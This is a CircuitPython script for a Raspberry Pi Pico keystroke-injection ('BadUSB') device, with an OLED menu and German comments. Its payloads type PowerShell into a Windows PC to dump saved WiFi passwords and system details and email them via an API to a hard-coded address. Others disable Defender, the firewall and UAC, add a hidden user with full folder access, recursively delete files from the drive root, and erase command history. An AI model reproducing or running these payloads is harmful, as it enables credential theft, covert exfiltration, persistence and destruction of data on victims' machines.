import board
import busio
import adafruit_ssd1306
import time
import digitalio
import time
import usb_hid
import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode
from adafruit_hid.keyboard_layout_win_de import KeyboardLayout
import random

try:
    from secrets import API_KEY
except ImportError:
    API_KEY = "DEIN_API_KEY_HIER"






#Oled screen variablen managment
i2c = busio.I2C(scl=board.GP11, sda=board.GP10)
oled = adafruit_ssd1306.SSD1306_I2C(128, 64, i2c)

#HID Keyboard Setup
kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayout(kbd)


#Button Links setup
button_links = digitalio.DigitalInOut(board.GP27)
button_links.direction = digitalio.Direction.INPUT
button_links.pull = digitalio.Pull.UP

#Button Rechts setup
button_rechts = digitalio.DigitalInOut(board.GP22)
button_rechts.direction = digitalio.Direction.INPUT
button_rechts.pull = digitalio.Pull.UP

#Button Mitte setup
button_mitte = digitalio.DigitalInOut(board.GP26)
button_mitte.direction = digitalio.Direction.INPUT
button_mitte.pull = digitalio.Pull.UP

#Schalter und ohne GUI betätigung
hauptschalter = digitalio.DigitalInOut(board.GP0)
hauptschalter.direction = digitalio.Direction.INPUT
hauptschalter.pull = digitalio.Pull.UP

payload1gp1 = digitalio.DigitalInOut(board.GP1)
payload1gp1.direction = digitalio.Direction.INPUT
payload1gp1.pull = digitalio.Pull.UP

payload2gp2 = digitalio.DigitalInOut(board.GP2)
payload2gp2.direction = digitalio.Direction.INPUT
payload2gp2.pull = digitalio.Pull.UP

payload3gp3 = digitalio.DigitalInOut(board.GP3)
payload3gp3.direction = digitalio.Direction.INPUT
payload3gp3.pull = digitalio.Pull.UP

payload4gp4 = digitalio.DigitalInOut(board.GP4)
payload4gp4.direction = digitalio.Direction.INPUT
payload4gp4.pull = digitalio.Pull.UP

payload5gp5 = digitalio.DigitalInOut(board.GP5)
payload5gp5.direction = digitalio.Direction.INPUT
payload5gp5.pull = digitalio.Pull.UP

payload6gp6 = digitalio.DigitalInOut(board.GP6)
payload6gp6.direction = digitalio.Direction.INPUT
payload6gp6.pull = digitalio.Pull.UP

payload7gp7 = digitalio.DigitalInOut(board.GP7)
payload7gp7.direction = digitalio.Direction.INPUT
payload7gp7.pull = digitalio.Pull.UP





#Befehle
befehle = ["rickroll","dir/s","system analysis","WIFI Passwords","Programmer Setup","kill code","Ipconfig","shutdown","hidden user","dissable security","enable security"]

#Front end Variablen
screen_text = None
current_window = random.randint(1,len(befehle) - 1)

#Backend
payload = False

#Injection Funktion:
def show_injection(oled):
    oled.fill(0)
    oled.text("INJECTING...", 20, 0, 1)
    oled.rect(10, 25, 50, 10, 1)
    oled.rect(60, 23, 5, 14, 1)
    oled.line(65, 30, 120, 30, 1)
    oled.fill_rect(10, 45, 80, 6, 1)
    oled.show()
#Payloads Definitionen
def rickroll():
    time.sleep(3)

    kbd.press(Keycode.WINDOWS, Keycode.R)
    kbd.release_all()

    time.sleep(1.5)

    layout.write("https://rickroll.it")

    kbd.press(Keycode.ENTER)
    kbd.release_all()
def dissable_all_security_systems():
    admin_powershell()
    layout.write(r'''if(!([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole("Administrator")){exit};Set-MpPreference -DisableRealtimeMonitoring $true -DisableIOAVProtection $true 2>$null;Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False;Set-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" EnableLUA 0;Set-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" SmartScreenEnabled "Off"''')
    kbd.press(Keycode.ENTER)
    kbd.release_all()
def enable_all_security_systems():
    admin_powershell()
    layout.write(r'''if(!([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole("Administrator")){exit};Set-MpPreference -DisableRealtimeMonitoring $false -DisableIOAVProtection $false 2>$null;Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled True;Set-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" EnableLUA 1;Set-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" SmartScreenEnabled "Warn"''')
    kbd.press(Keycode.ENTER)
    kbd.release_all()
def ipconfig():
    kbd.press(Keycode.WINDOWS,Keycode.R)
    kbd.release_all()
    time.sleep(1.5)
    layout.write("powershell")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1)
    layout.write(r'Start-Transcript -Path "$env:USERPROFILE\Desktop\wlnpsswd.txt"')
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("ipconfig")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("Stop-Transcript")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    layout.write("""$datum   = (Get-Date).ToString("dd-MM-yyyy")
$uhrzeit = (Get-Date).ToString("HH-mm-ss")
$pcname  = $env:COMPUTERNAME

$dateiname = "WLAN_${datum}_${pcname}_${uhrzeit}.txt"
""")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(2)
    layout.write('$apikey = "' + API_KEY + '"')
    layout.write(r"""


$datei = "$env:USERPROFILE\Desktop\wlnpsswd.txt"
$dateiinhalt = [Convert]::ToBase64String([IO.File]::ReadAllBytes($datei))

$body = @{
    sender = @{
        name = "Sally"
        email = "sumsumoshidbadusb@gmail.com"
    }
    to = @(
        @{
            email = "theo.diesch@gmail.com"
            name = "Süm-Süm"
        }
    )
    subject = "Ipconfig"
    textContent = "Dies sind die Ergebnisse von Ipconfig vom ${datum} Der Scan wurde erfolgreich ausgefuehrt
    um ${uhrzeit} das Zielgerät war ${pcname}."
    attachment = @(
        @{
            content = $dateiinhalt
            name = $dateiname
        }
    )
} | ConvertTo-Json -Depth 10

$headers = @{
    "accept" = "application/json"
    "content-type" = "application/json"
    "api-key" = $apikey
}

Invoke-RestMethod -Uri "https://api.brevo.com/v3/smtp/email" -Method POST -Headers $headers -Body $body

                """)
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    clean()
def kill_code():
    admin_powershell()
    layout.write(r"""#ACHTUNG KILL CODE 5 Sekunden Zeit""")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(5)
    layout.write("cd \ ")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1)
    layout.write("Remove-Item -Recurse *")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
def shutdown(zeit):
    kbd.press(Keycode.WINDOWS,Keycode.R)
    kbd.release_all()
    time.sleep(1.5)
    layout.write("powershell")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(2)
    layout.write(f"shutdown /s /t {zeit}")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1)
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1)
    clean()
def programmer_setup():
    time.sleep(1)
    kbd.press(Keycode.WINDOWS)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("Thonny")
    time.sleep(0.5)
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS,Keycode.D)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("Signal")
    time.sleep(0.5)
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS,Keycode.D)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("code")
    time.sleep(0.5)
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS,Keycode.D)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS,Keycode.R)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("https://chatgpt.com/")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS,Keycode.D)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS,Keycode.R)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("https://duckduckgo.com/?q=pi+pico+pins&source=chrome.ob&ia=images&iax=images&iai=https%3A%2F%2Fstatic.cytron.io%2Fimage%2Fcatalog%2Fproducts%2FRPI-PICO-W%2FRPI-PICO-W-Pins.jpg")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1)
    kbd.press(Keycode.WINDOWS,Keycode.NINE)
    kbd.release_all()
def dir_s():
    time.sleep(1)
    kbd.press(Keycode.WINDOWS,Keycode.D)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS,Keycode.R)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("cmd")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(2)
    layout.write("color a")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("dir/s")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS,Keycode.UP_ARROW)
    kbd.release_all()
def system_analysis_raw():
    time.sleep(0.5)
    kbd.press(Keycode.WINDOWS,Keycode.R)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("powershell")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1.5)
    kbd.press(Keycode.WINDOWS,Keycode.UP_ARROW)
    kbd.release_all()
    time.sleep(0.5)
    layout.write(r'Start-Transcript -Path "$env:USERPROFILE\Desktop\log.txt"')
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1)
    layout.write("hostname | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(6)
    layout.write("ver | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("hostname | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("ipconfig | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("ipconfig /all | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1)
    layout.write("ping google.com | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(7)
    layout.write("nslookup google.com | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("netstat -ano | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(2)
    layout.write("tasklist | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(3)
    layout.write("net user | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1)
    layout.write("netsh advfirewall show allprofiles | Out-Host")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(2)
    layout.write("Stop-Transcript")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(3)
    layout.write('$apikey = "' + API_KEY + '"')
    layout.write(r"""


$datei = "$env:USERPROFILE\Desktop\log.txt"
$dateiname = "system_info.txt"
$dateiinhalt = [Convert]::ToBase64String([IO.File]::ReadAllBytes($datei))

$body = @{
    sender = @{
        name = "Sally"
        email = "sumsumoshidbadusb@gmail.com"
    }
    to = @(
        @{
            email = "theo.diesch@gmail.com"
            name = "Süm-Süm"
        }
    )
    subject = "SYSTEM Analysis"
    textContent = "Das ist der Text der E-Mail"
    attachment = @(
        @{
            content = $dateiinhalt
            name = $dateiname
        }
    )
} | ConvertTo-Json -Depth 10

$headers = @{
    "accept" = "application/json"
    "content-type" = "application/json"
    "api-key" = $apikey
}

Invoke-RestMethod -Uri "https://api.brevo.com/v3/smtp/email" -Method POST -Headers $headers -Body $body

                """)
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    clean()
def wlan_passwort_cracker():
    kbd.press(Keycode.WINDOWS,Keycode.R)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("powershell")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1)
    kbd.press(Keycode.WINDOWS,Keycode.UP_ARROW)
    kbd.release_all()
    time.sleep(1)
    layout.write(r'Start-Transcript -Path "$env:USERPROFILE\Desktop\wlnpsswd.txt"')
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("""$profileNames = (netsh wlan show profiles) | ForEach-Object {
    if ($_ -match "^\s+.+\s*:\s*(.+)$") {
        $matches[1].Trim()
    }
} | Where-Object { $_ -and $_.Length -gt 0 }

$found  = 0
$noPass = 0
$total  = ($profileNames | Measure-Object).Count

Write-Host ""
Write-Host "============================================" -ForegroundColor Cyan
Write-Host "      WLAN PASSWORT UEBERSICHT              " -ForegroundColor Cyan
Write-Host "============================================" -ForegroundColor Cyan
Write-Host ""

foreach ($name in $profileNames) {

    if (-not $name -or $name.Length -eq 0) { continue }

    $details = netsh wlan show profile name="`"$name`"" key=clear

    $passLine = $details | Where-Object {
        $safe = $_ -replace "[^a-zA-Z0-9\s:]", "?"
        $safe -match "(?i)inhalt|content"
    } | Where-Object {
        ($_ -split ":", 2).Count -eq 2 -and ($_ -split ":", 2)[1].Trim().Length -gt 0
    }

    if ($passLine) {
        $password = ($passLine -split ":")[-1].Trim()

        if ($password -and $password.Length -gt 0) {
            Write-Host "WLAN    : $name" -ForegroundColor Green
            Write-Host "Passwort: $password" -ForegroundColor Yellow
            Write-Host "--------------------------------------------"
            $found++
        } else {
            Write-Host "WLAN    : $name" -ForegroundColor Gray
            Write-Host "Passwort: (leer gespeichert)" -ForegroundColor Gray
            Write-Host "--------------------------------------------"
            $noPass++
        }
    } else {
        Write-Host "WLAN    : $name" -ForegroundColor DarkGray
        Write-Host "Passwort: (kein WPA-Key)" -ForegroundColor DarkGray
        Write-Host "--------------------------------------------"
        $noPass++
    }
}

# ============================================================
Write-Host ""
Write-Host "============================================" -ForegroundColor Cyan
Write-Host "FERTIG: $total WLANs geprueft" -ForegroundColor Cyan
Write-Host "  Mit Passwort : $found" -ForegroundColor Green
Write-Host "  Ohne Passwort: $noPass" -ForegroundColor DarkGray
Write-Host "============================================" -ForegroundColor Cyan
""")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(3)
    layout.write("Stop-Transcript")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    layout.write("""$datum   = (Get-Date).ToString("yyyy-MM-dd")
$uhrzeit = (Get-Date).ToString("HH-mm-ss")
$pcname  = $env:COMPUTERNAME

$dateiname = "WLAN_${datum}_${pcname}_${uhrzeit}.txt"
""")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(2)
    layout.write('$apikey = "' + API_KEY + '"')
    layout.write(r"""


$datei = "$env:USERPROFILE\Desktop\wlnpsswd.txt"
$dateiinhalt = [Convert]::ToBase64String([IO.File]::ReadAllBytes($datei))

$body = @{
    sender = @{
        name = "Sally"
        email = "sumsumoshidbadusb@gmail.com"
    }
    to = @(
        @{
            email = "theo.diesch@gmail.com"
            name = "Süm-Süm"
        }
    )
    subject = "WIFI Passwords Cracking Tool Süm-Süm OS"
    textContent = "Dies sind die WIFI Passwoerter von dem ${datum} Der Scan wurde erfolgreich ausgefuehrt
    um ${uhrzeit} das Zielgerät war ${pcname} es gab insgesamt ${total} gefundene WIFIS davon waren ${noPass} WIFI´s ohne Passwort und ${found} mit
    gefundenen Passwoertern die in der Datei angehängt sind."
    attachment = @(
        @{
            content = $dateiinhalt
            name = $dateiname
        }
    )
} | ConvertTo-Json -Depth 10

$headers = @{
    "accept" = "application/json"
    "content-type" = "application/json"
    "api-key" = $apikey
}

Invoke-RestMethod -Uri "https://api.brevo.com/v3/smtp/email" -Method POST -Headers $headers -Body $body

                """)
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.5)
    clean()
def adduser_sally_hidden():
    admin_powershell()
    layout.write(r"""Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList "-NoProfile -Command `"Remove-LocalUser sally -EA 0;`$p=ConvertTo-SecureString 'kim' -AsPlainText -Force;New-LocalUser sally -Password `$p -PasswordNeverExpires;Add-LocalGroupMember -Group 'Benutzer' -EA 0 -Member sally;Add-LocalGroupMember -Group 'Users' -EA 0 -Member sally;Get-ChildItem 'C:\Users' -Directory|?{`$_.Name-notin'sally','Administrator','Guest','Gast','Default','Default User','Public','desktop.ini'}|%{`$a=Get-Acl `$_.FullName;`$a.SetAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule('sally','FullControl','ContainerInherit,ObjectInherit','None','Allow')));Set-Acl `$_.FullName `$a}`"" ; exit""")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
def clean():
    layout.write(r"""Clear-History; Remove-Item (Get-PSReadLineOption).HistorySavePath -ErrorAction SilentlyContinue; exit""")
    kbd.press(Keycode.ENTER)
    kbd.release_all()
def admin_powershell():
    kbd.press(Keycode.WINDOWS,Keycode.R)
    kbd.release_all()
    time.sleep(0.5)
    layout.write("powershell")
    kbd.press(Keycode.CONTROL, Keycode.SHIFT, Keycode.ENTER)
    kbd.release_all()
    time.sleep(2)
    kbd.press(Keycode.TAB)
    kbd.release_all()
    time.sleep(1)
    kbd.press(Keycode.TAB)
    kbd.release_all()
    time.sleep(1)
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(1.5)
#Payloads Ende jetzt UI defs:
def pfeil_links(gedrückt):
    if gedrückt == False:
        #spitzte
        oled.pixel(1,29,1)
        #1
        oled.pixel(2,30,1)
        oled.pixel(2,28,1)
        #2
        oled.pixel(3,31,1)
        oled.pixel(3,27,1)
        #3
        oled.pixel(4,32,1)
        oled.pixel(4,26,1)
        #4
        oled.pixel(5,33,1)
        oled.pixel(5,25,1)
        #rand
        oled.line(6,34,6,24,1)
    if gedrückt == True:
        oled.pixel(1,29,1)
        #1
        oled.line(2, 28, 2, 30, 1)

        #2
        oled.line(3, 27, 3, 31, 1)

        #3
        oled.line(4, 26, 4, 32, 1)

        #4
        oled.line(5, 25, 5, 33, 1)
        oled.line(6,34,6,24,1)
def pfeil_rechts(gedrückt):
    if gedrückt == False:
        # spitze
        oled.pixel(126,29,1)

        #1
        oled.pixel(125,30,1)
        oled.pixel(125,28,1)

        #2
        oled.pixel(124,31,1)
        oled.pixel(124,27,1)

        #3
        oled.pixel(123,32,1)
        oled.pixel(123,26,1)

        #4
        oled.pixel(122,33,1)
        oled.pixel(122,25,1)

        # rand
        oled.line(121,34,121,24,1)

    if gedrückt == True:
        # spitze
        oled.pixel(126,29,1)

        #1
        oled.line(125,28,125,30,1)

        #2
        oled.line(124,27,124,31,1)

        #3
        oled.line(123,26,123,32,1)

        #4
        oled.line(122,25,122,33,1)

        # rand
        oled.line(121,34,121,24,1)
payload_ausgefuehrt = False
zeit_shutdown = 120
zahl_ausgewählt = False
while True:
    if hauptschalter.value == True:
        if button_links.value == 0:
            pfeil_links(True)
            oled.show()
            if current_window == 0:
                current_window = len(befehle) - 1
            else:
                current_window -= 1
        if  button_rechts.value == 0:
            pfeil_rechts(True)
            oled.show()
            if current_window == len(befehle) -1:
                current_window = 0
            else:
                current_window += 1
        #mitt button ( payload check)
                          
        if button_mitte.value == 0:
            payload = True
            #UI
            if befehle[current_window] != "shutdown":
                show_injection(oled)
            
            if befehle[current_window] == "rickroll":
                rickroll()
                payload = False
            if befehle[current_window] == "Programmer Setup":
                programmer_setup()
                payload = False
            if befehle[current_window] == "dir/s":
                dir_s()
                payload = False
            if befehle[current_window] == "system analysis":
                system_analysis_raw()
                payload = False
            if befehle[current_window] == "WIFI Passwords":
                wlan_passwort_cracker()
                payload = False
            if befehle[current_window] == "kill code":
                kill_code()
                payload = False
            if befehle[current_window] == "Ipconfig":
                ipconfig()
                payload = False
            if befehle[current_window] == "hidden user":
                adduser_sally_hidden()
                payload = False
            if befehle[current_window] == "dissable security":
                dissable_all_security_systems()
                payload = False
            if befehle[current_window] == "enable security":
                enable_all_security_systems()
                payload = False
            if befehle[current_window] == "shutdown":
                #shutdown /a
                oled.fill(0)
                oled.text(str(zeit_shutdown),64,32,1)
                oled.show()
                while zahl_ausgewählt == False:
                    if button_rechts.value == 0:
                        zeit_shutdown += 1
                    elif button_links.value == 0:
                        zeit_shutdown -= 1
                    elif button_mitte.value == 0:
                        oled.fill(0)
                        oled.text("Shutdown",20,10,1)
                        oled.text("in",20,20,1)
                        oled.text(str(zeit_shutdown),40,30,1)
                        oled.text("Sekunden",20,40,1)
                        oled.show()
                        time.sleep(1)
                        shutdown(zeit_shutdown)
                        payload = False
                        break
                    else:
                        pass
                    oled.fill(0)
                    oled.text(str(zeit_shutdown),64, 32,1)
                    oled.show()
        #der screen update aber nur wenn es kein injection gibt
        if payload == False:
            oled.fill(0)
            screen_text = befehle[current_window]
            oled.text(screen_text,15,25,1)
            pfeil_rechts(False)
            pfeil_links(False)
            oled.show()
    else:
        oled.fill(0)
        oled.text("1 = rickroll",5,10,1)
        oled.text("2 = dir/s",5,16,1)
        oled.text("3 = system info",5,22,1)
        oled.text("4 = WIFI Cracking",5,28,1)
        oled.text("5 = Kill Code",5,34,1)
        oled.text("6 = Ipconfig",5,40,1)
        oled.text("7 = Hidden User",5,46,1)
        oled.text("10 = Dev-Mode",5,52,1)
        oled.show()
        
        if payload1gp1.value == False and payload_ausgefuehrt == False:
            payload_ausgefuehrt = True
            show_injection(oled)
            rickroll()
        elif payload2gp2.value == False and payload_ausgefuehrt == False:
            payload_ausgefuehrt = True
            show_injection(oled)
            dir_s()
        elif payload3gp3.value == False and payload_ausgefuehrt == False:
            payload_ausgefuehrt = True
            show_injection(oled)
            system_analysis_raw()
        elif payload4gp4.value == False and payload_ausgefuehrt == False:
            payload_ausgefuehrt = True
            show_injection(oled)
            wlan_passwort_cracker()
        elif payload5gp5.value == False and payload_ausgefuehrt == False:
            payload_ausgefuehrt = True
            show_injection(oled)
            kill_code()
        elif payload6gp6.value == False and payload_ausgefuehrt == False:
            payload_ausgefuehrt = True
            show_injection(oled)
            ipconfig()
        elif payload7gp7.value == False and payload_ausgefuehrt == False:
            payload_ausgefuehrt = True
            show_injection(oled)
            adduser_sally_hidden()
        else:
            pass
        time.sleep(0.1)